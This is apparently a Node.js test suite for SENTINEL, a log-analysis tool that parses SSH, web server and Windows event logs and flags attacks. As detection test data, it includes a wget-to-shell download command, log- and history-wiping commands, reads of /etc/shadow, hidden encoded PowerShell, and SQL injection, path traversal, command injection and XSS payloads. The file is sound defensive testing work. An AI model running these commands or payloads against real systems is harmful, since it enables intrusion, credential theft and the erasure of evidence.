// SENTINEL tests. Run with: node tests/engine.test.js
// Needs Node 18 or newer. No packages to install.
'use strict';
const assert = require('node:assert/strict');
const path = require('node:path');
const E = require(path.join(__dirname, '..', 'engine.js'));
const SAMPLES = require(path.join(__dirname, '..', 'samples.js'));

let passed = 0, failed = 0;
function test(name, fn) {
  try { fn(); passed++; console.log('  ok   ' + name); }
  catch (e) { failed++; console.log('  FAIL ' + name + '\n       ' + e.message); }
}

const DHAKA = { tzOffsetMin: 360, year: 2026 };
const parse = (text, opts) => E.parseText(text, Object.assign({}, DHAKA, opts));
const run = (text, rules) => E.analyze(parse(text).events, { tzOffsetMin: 360, rules });
const ruleIds = r => r.findings.map(f => f.rule);
const lines = (n, fn) => Array.from({ length: n }, (_, i) => fn(i)).join('\n');
const sshFail = (i, user, ip, min) => `Dec 20 02:${String(min != null ? min : Math.floor(i / 6)).padStart(2, '0')}:${String((i * 10) % 60).padStart(2, '0')} web01 sshd[${100 + i}]: Failed password for ${user} from ${ip} port ${40000 + i} ssh2`;

console.log('Self-check (the same checks as the page\u2019s button)');
for (const c of E.selfCheck(SAMPLES)) test(c.name, () => assert.ok(c.ok, c.detail));

console.log('\nReading Linux logs');
test('classic syslog failed login', () => {
  const e = E.parseAuthLine('Dec 20 02:45:01 web01 sshd[3100]: Failed password for invalid user admin from 192.0.2.77 port 51822 ssh2', DHAKA);
  assert.equal(e.action, 'login_failure');
  assert.equal(e.user, 'admin');
  assert.equal(e.srcIp, '192.0.2.77');
  assert.equal(e.invalidUser, true);
  assert.equal(e.host, 'web01');
  assert.equal(new Date(e.ts).toISOString(), '2026-12-19T20:45:01.000Z');   // 02:45 in Dhaka
});
test('modern ISO syslog keeps its own time zone', () => {
  const e = E.parseAuthLine('2026-12-20T02:53:10.123456+06:00 web01 sshd[3301]: Accepted password for deploy from 198.51.100.23 port 51822 ssh2', { tzOffsetMin: 0 });
  assert.equal(e.action, 'login_success');
  assert.equal(e.user, 'deploy');
  assert.equal(new Date(e.ts).toISOString(), '2026-12-19T20:53:10.123Z');
});
test('sudo command, sudo refusal and wrong passwords', () => {
  const a = E.parseAuthLine('Dec 20 02:55:00 web01 sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash', DHAKA);
  assert.deepEqual([a.action, a.user, a.runAs, a.command], ['sudo', 'deploy', 'root', '/bin/bash']);
  const b = E.parseAuthLine('Dec 20 10:42:07 web01 sudo:     alex : user NOT in sudoers ; TTY=pts/2 ; PWD=/home/alex ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow', DHAKA);
  assert.deepEqual([b.action, b.user, b.command], ['sudo_denied', 'alex', '/usr/bin/cat /etc/shadow']);
  const c = E.parseAuthLine('Dec 20 10:43:00 web01 sudo:     alex : 3 incorrect password attempts ; TTY=pts/2 ; PWD=/home/alex ; USER=root ; COMMAND=/usr/bin/su', DHAKA);
  assert.deepEqual([c.action, c.attempts], ['sudo_denied', 3]);
});
test('useradd and usermod', () => {
  const a = E.parseAuthLine('Dec 20 02:56:00 web01 useradd[3322]: new user: name=sysupdate, UID=1002, GID=1002, home=/home/sysupdate, shell=/bin/bash', DHAKA);
  assert.deepEqual([a.action, a.target], ['account_created', 'sysupdate']);
  const b = E.parseAuthLine("Dec 20 02:56:18 web01 usermod[3330]: add 'sysupdate' to group 'sudo'", DHAKA);
  assert.deepEqual([b.action, b.target, b.group], ['group_add', 'sysupdate', 'sudo']);
});
test('other syslog lines are kept as plain events', () => {
  const e = E.parseAuthLine('Dec 20 00:17:01 web01 CRON[2981]: pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)', DHAKA);
  assert.equal(e.action, 'other');
});
test('text that is not a log is counted as not understood', () => {
  const r = parse('hello world\njust some notes');
  assert.equal(r.events.length, 0);
  assert.equal(r.unparsed, 2);
});

console.log('\nReading web server logs');
test('combined log format', () => {
  const e = E.parseWebLine('203.0.113.45 - - [20/Dec/2026:02:27:15 +0600] "GET /download.php?file=../../etc/passwd HTTP/1.1" 200 1832 "-" "curl/8.5.0"');
  assert.deepEqual([e.srcIp, e.method, e.path, e.status, e.bytes, e.ua], ['203.0.113.45', 'GET', '/download.php?file=../../etc/passwd', 200, 1832, 'curl/8.5.0']);
  assert.equal(new Date(e.ts).toISOString(), '2026-12-19T20:27:15.000Z');
});
test('request with spaces in it (a raw attack)', () => {
  const e = E.parseWebLine(`192.0.2.9 - - [20/Dec/2026:03:00:00 +0600] "GET /item?id=1' OR '1'='1 HTTP/1.1" 500 10 "-" "x"`);
  assert.equal(e.path, "/item?id=1' OR '1'='1");
  assert.equal(e.status, 500);
});
test('common log format without referrer and agent', () => {
  const e = E.parseWebLine('10.0.0.1 - bob [20/Dec/2026:03:00:00 +0000] "POST /login HTTP/1.0" 302 -');
  assert.deepEqual([e.user, e.method, e.status, e.bytes], ['bob', 'POST', 302, 0]);
});

console.log('\nReading Windows events');
test('flat JSON record', () => {
  const e = E.parseWindowsRecord({ TimeCreated: '2026-12-20T03:20:04+06:00', EventID: 4625, TargetUserName: 'Administrator', IpAddress: '203.0.113.200', LogonType: 10, Computer: 'WIN-FS01' }, DHAKA);
  assert.deepEqual([e.action, e.user, e.srcIp, e.logonType, e.host], ['login_failure', 'Administrator', '203.0.113.200', 10, 'WIN-FS01']);
});
test('PowerShell Get-WinEvent JSON with a Message and /Date()/ time', () => {
  const rec = { TimeCreated: '/Date(1797715204000)/', Id: 4625, MachineName: 'PC1', Message: 'An account failed to log on.\r\n\r\nSubject:\r\n\tSecurity ID:\t\tS-1-0-0\r\n\tAccount Name:\t\t-\r\n\r\nLogon Type:\t\t\t3\r\n\r\nAccount For Which Logon Failed:\r\n\tSecurity ID:\t\tS-1-0-0\r\n\tAccount Name:\t\tbackup\r\n\r\nNetwork Information:\r\n\tWorkstation Name:\tKALI\r\n\tSource Network Address:\t198.51.100.9\r\n\tSource Port:\t\t0' };
  const e = E.parseWindowsRecord(rec, DHAKA);
  assert.deepEqual([e.action, e.user, e.srcIp, e.logonType, e.ts], ['login_failure', 'backup', '198.51.100.9', 3, 1797715204000]);
});
test('Event Viewer CSV export, with the message in a column without a name', () => {
  const csv = 'Level,Date and Time,Source,Event ID,Task Category\r\n' +
    'Information,12/20/2026 3:20:04 AM,Microsoft-Windows-Security-Auditing,4625,Logon,"An account failed to log on.\r\n\r\nAccount For Which Logon Failed:\r\n\tAccount Name:\t\tAdministrator\r\n\r\nNetwork Information:\r\n\tSource Network Address:\t203.0.113.200"\r\n' +
    'Information,12/20/2026 3:30:00 AM,Microsoft-Windows-Eventlog,1102,Log clear,"The audit log was cleared."\r\n';
  const r = parse(csv);
  assert.equal(r.format, 'csv');
  assert.equal(r.events.length, 2);
  assert.deepEqual([r.events[0].action, r.events[0].user, r.events[0].srcIp], ['login_failure', 'Administrator', '203.0.113.200']);
  assert.equal(new Date(r.events[0].ts).toISOString(), '2026-12-19T21:20:04.000Z');
  assert.equal(r.events[1].action, 'log_cleared');
});
test('machine accounts logging in are treated as background noise', () => {
  const e = E.parseWindowsRecord({ TimeCreated: '2026-12-20T09:03:02+06:00', EventID: 4624, TargetUserName: 'WIN-FS01$', LogonType: 3, IpAddress: '10.0.0.2' }, DHAKA);
  assert.equal(e.action, 'other');
});
test('JSON lines and SENTINEL\u2019s own event format', () => {
  const text = '{"ts":"2026-12-20T02:00:00Z","action":"login_failure","srcIp":"192.0.2.1","user":"root","host":"edge"}\n{"message":"Dec 20 02:00:05 web01 sshd[1]: Accepted password for root from 192.0.2.1 port 1 ssh2"}';
  const r = parse(text);
  assert.equal(r.events.length, 2);
  assert.equal(r.events[0].source, 'json');
  assert.equal(r.events[1].action, 'login_success');
});
test('normalized events round-trip through the collector format', () => {
  const e = parse('Dec 20 02:45:01 web01 sshd[3100]: Failed password for root from 198.51.100.23 port 51822 ssh2').events[0];
  const back = E.parseJsonRecord(JSON.parse(JSON.stringify(E.normalizedEvent(e))), DHAKA);
  assert.deepEqual([back.ts, back.action, back.user, back.srcIp, back.host], [e.ts, e.action, e.user, e.srcIp, e.host]);
});

console.log('\nDetection rules');
test('brute force fires at the threshold, not below it', () => {
  assert.ok(ruleIds(run(lines(10, i => sshFail(i, 'root', '198.51.100.23')))).includes('brute-force'));
  assert.ok(!ruleIds(run(lines(9, i => sshFail(i, 'root', '198.51.100.23')))).includes('brute-force'));
});
test('failures spread over hours are not a brute force', () => {
  const text = lines(12, i => `Dec 20 ${String(i).padStart(2, '0')}:00:00 web01 sshd[${i}]: Failed password for root from 198.51.100.23 port 1 ssh2`);
  assert.ok(!ruleIds(run(text)).includes('brute-force'));
});
test('the brute-force threshold can be changed', () => {
  const text = lines(6, i => sshFail(i, 'root', '198.51.100.23'));
  assert.ok(ruleIds(run(text, { 'brute-force': { params: { threshold: 5 } } })).includes('brute-force'));
});
test('a rule can be turned off', () => {
  const text = lines(12, i => sshFail(i, 'root', '198.51.100.23'));
  assert.ok(!ruleIds(run(text, { 'brute-force': { enabled: false } })).includes('brute-force'));
});
test('password spraying needs many different accounts', () => {
  const users = ['admin', 'test', 'oracle', 'git', 'pi'];
  assert.ok(ruleIds(run(lines(5, i => sshFail(i, users[i], '192.0.2.77', 1)))).includes('password-spray'));
  assert.ok(!ruleIds(run(lines(5, i => sshFail(i, 'root', '192.0.2.77', 1)))).includes('password-spray'));
});
test('a login after many failures is critical', () => {
  const text = lines(6, i => sshFail(i, 'deploy', '198.51.100.23', 1)) + '\nDec 20 02:05:00 web01 sshd[9]: Accepted password for deploy from 198.51.100.23 port 1 ssh2';
  const f = run(text).findings.find(x => x.rule === 'brute-force-success');
  assert.ok(f);
  assert.equal(f.severity, 'critical');
});
test('a normal key login is not flagged', () => {
  const r = run('Dec 20 09:14:50 web01 sshd[4410]: Accepted publickey for shahir from 10.0.0.5 port 50122 ssh2');
  assert.equal(r.findings.length, 0);
});
test('off-hours login uses the log\u2019s own clock', () => {
  assert.ok(ruleIds(run('Dec 20 03:10:00 web01 sshd[1]: Accepted publickey for shahir from 10.0.0.5 port 1 ssh2')).includes('off-hours-login'));
});
test('sudo actions are linked to the address that logged in', () => {
  const r = run('Dec 20 02:53:10 web01 sshd[1]: Accepted password for deploy from 198.51.100.23 port 1 ssh2\nDec 20 02:55:00 web01 sudo:   deploy : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/bash');
  const f = r.findings.find(x => x.rule === 'root-shell');
  assert.equal(f.ip, '198.51.100.23');
});
test('useradd is credited to whoever had a root shell open', () => {
  const r = run('Dec 20 02:55:00 web01 sudo:   deploy : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/bash\nDec 20 02:56:00 web01 useradd[3]: new user: name=sysupdate, UID=1002');
  assert.match(r.findings.find(x => x.rule === 'new-account').detail, /Probably created by deploy/);
});
test('the sudo group is an admin group, a normal group is not', () => {
  assert.ok(ruleIds(run("Dec 20 02:56:18 web01 usermod[1]: add 'x' to group 'sudo'")).includes('admin-group-add'));
  assert.ok(!ruleIds(run("Dec 20 02:56:18 web01 usermod[1]: add 'x' to group 'audio'")).includes('admin-group-add'));
});
test('wiping logs and history', () => {
  const r = run('Dec 20 02:58:00 web01 sudo:   deploy : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/shred -u /var/log/auth.log.1\nDec 20 02:59:00 web01 sudo:   deploy : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/rm -f /home/deploy/.bash_history');
  const techs = r.findings.filter(f => f.rule === 'log-cleared').map(f => f.techniques[0]).sort();
  assert.deepEqual(techs, ['T1070.002', 'T1070.003']);
});
test('download piped into a shell', () => {
  assert.ok(ruleIds(run('Dec 20 02:57:00 web01 sudo:   deploy : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c wget -q http://203.0.113.66/x.sh -O- | sh')).includes('download-exec'));
});
test('encoded PowerShell is decoded', () => {
  const enc = Buffer.from('Write-Output hello', 'utf16le').toString('base64');
  const r = E.analyze([E.parseWindowsRecord({ TimeCreated: '2026-12-20T03:26:00+06:00', EventID: 4688, CommandLine: 'powershell.exe -nop -w hidden -enc ' + enc }, DHAKA)], {});
  const f = r.findings.find(x => x.rule === 'powershell');
  assert.match(f.detail, /Write-Output hello/);
  assert.deepEqual(f.techniques, ['T1059.001', 'T1027']);
});
test('service from a public folder is high severity', () => {
  const r = E.analyze([E.parseWindowsRecord({ TimeCreated: '2026-12-20T03:27:00+06:00', EventID: 7045, ServiceName: 'X', ImagePath: 'C:\\Users\\Public\\svc.exe' }, DHAKA)], {});
  assert.equal(r.findings[0].severity, 'high');
});

console.log('\nWeb attack rules');
const W = (path, status, ua) => `203.0.113.45 - - [20/Dec/2026:02:20:00 +0600] "GET ${path} HTTP/1.1" ${status || 200} 100 "-" "${ua || 'Mozilla/5.0'}"`;
for (const [name, path, rule] of [
  ['SQL injection, URL-encoded UNION', '/p.php?id=3%20UNION%20ALL%20SELECT%20NULL--', 'web-sqli'],
  ['SQL injection, OR 1=1', "/p.php?id=1' OR '1'='1", 'web-sqli'],
  ['SQL injection, time-based', '/p.php?id=3%20AND%20SLEEP(5)', 'web-sqli'],
  ['path traversal', '/d.php?file=../../../../etc/passwd', 'web-traversal'],
  ['path traversal, encoded', '/d.php?file=..%2f..%2fetc%2fshadow', 'web-traversal'],
  ['path traversal, double-encoded', '/d.php?file=%252e%252e%252fetc%252fpasswd', 'web-traversal'],
  ['command injection', '/ping.php?host=127.0.0.1%3Bcat%20/etc/passwd', 'web-cmdi'],
  ['cross-site scripting', '/search?q=%3Cscript%3Ealert(1)%3C/script%3E', 'web-xss'],
  ['secret file probe', '/.env', 'web-sensitive'],
  ['git folder probe', '/.git/config', 'web-sensitive']
]) test(name, () => assert.ok(ruleIds(run(W(path))).includes(rule), ruleIds(run(W(path))).join(',')));
test('normal pages set off nothing', () => {
  const r = run(['/', '/products?page=2&sort=price', '/search?q=red+shoes', '/static/app.js', '/blog/how-to-order', '/product.php?id=7'].map(p => W(p)).join('\n'));
  assert.deepEqual(ruleIds(r), []);
});
test('traversal that the server answered 200 OK is critical', () => {
  assert.equal(run(W('/d.php?file=../../etc/passwd', 200)).findings[0].severity, 'critical');
  assert.equal(run(W('/d.php?file=../../etc/passwd', 403)).findings[0].severity, 'high');
});
test('scanner tools are named', () => {
  assert.match(run(W('/', 200, 'sqlmap/1.8.11#stable (https://sqlmap.org)')).findings[0].title, /sqlmap/);
});
test('directory scanning needs many 404s', () => {
  assert.ok(ruleIds(run(lines(20, i => W('/guess' + i, 404)))).includes('web-scan'));
  assert.ok(!ruleIds(run(lines(19, i => W('/guess' + i, 404)))).includes('web-scan'));
});

console.log('\nThe full sample story');
test('the sample has no unreadable lines', () => {
  for (const s of SAMPLES) assert.equal(parse(s.text, { name: s.name }).unparsed, 0, s.name);
});
test('the three attackers are the top sources, each with a full score', () => {
  const events = [].concat(...SAMPLES.map(s => parse(s.text, { name: s.name }).events));
  const r = E.analyze(events, { tzOffsetMin: 360 });
  assert.deepEqual(r.sources.slice(0, 3).map(s => s.ip).sort(), ['198.51.100.23', '203.0.113.200', '203.0.113.45']);
  assert.ok(r.sources.slice(0, 3).every(s => s.score === 100));
  assert.ok(r.sources.find(s => s.ip === '198.51.100.23').tactics.includes('Persistence'));
});
test('every finding links to ATT&CK techniques SENTINEL knows', () => {
  const events = [].concat(...SAMPLES.map(s => parse(s.text, { name: s.name }).events));
  for (const f of E.analyze(events, {}).findings) for (const t of f.techniques) assert.ok(E.TECHNIQUES[t], t);
});

console.log('\nSafe output');
test('CSV export blocks spreadsheet formulas from log text', () => {
  assert.equal(E.toCsvCell('=HYPERLINK("x")'), `"'=HYPERLINK(""x"")"`);
  assert.equal(E.toCsvCell('+cmd'), "'+cmd");
  assert.equal(E.toCsvCell('plain'), 'plain');
});
test('JSON export holds the evidence lines', () => {
  const r = run(W('/.env', 200));
  const doc = JSON.parse(E.findingsToJson(r));
  assert.equal(doc.tool, 'SENTINEL');
  assert.match(doc.findings[0].evidence[0].raw, /\.env/);
});
test('ATT&CK links point at attack.mitre.org', () => {
  assert.equal(E.techniqueUrl('T1110.003'), 'https://attack.mitre.org/techniques/T1110/003/');
  assert.equal(E.techniqueUrl('T1190'), 'https://attack.mitre.org/techniques/T1190/');
});

console.log('\n' + passed + ' passed, ' + failed + ' failed');
process.exit(failed ? 1 : 0);
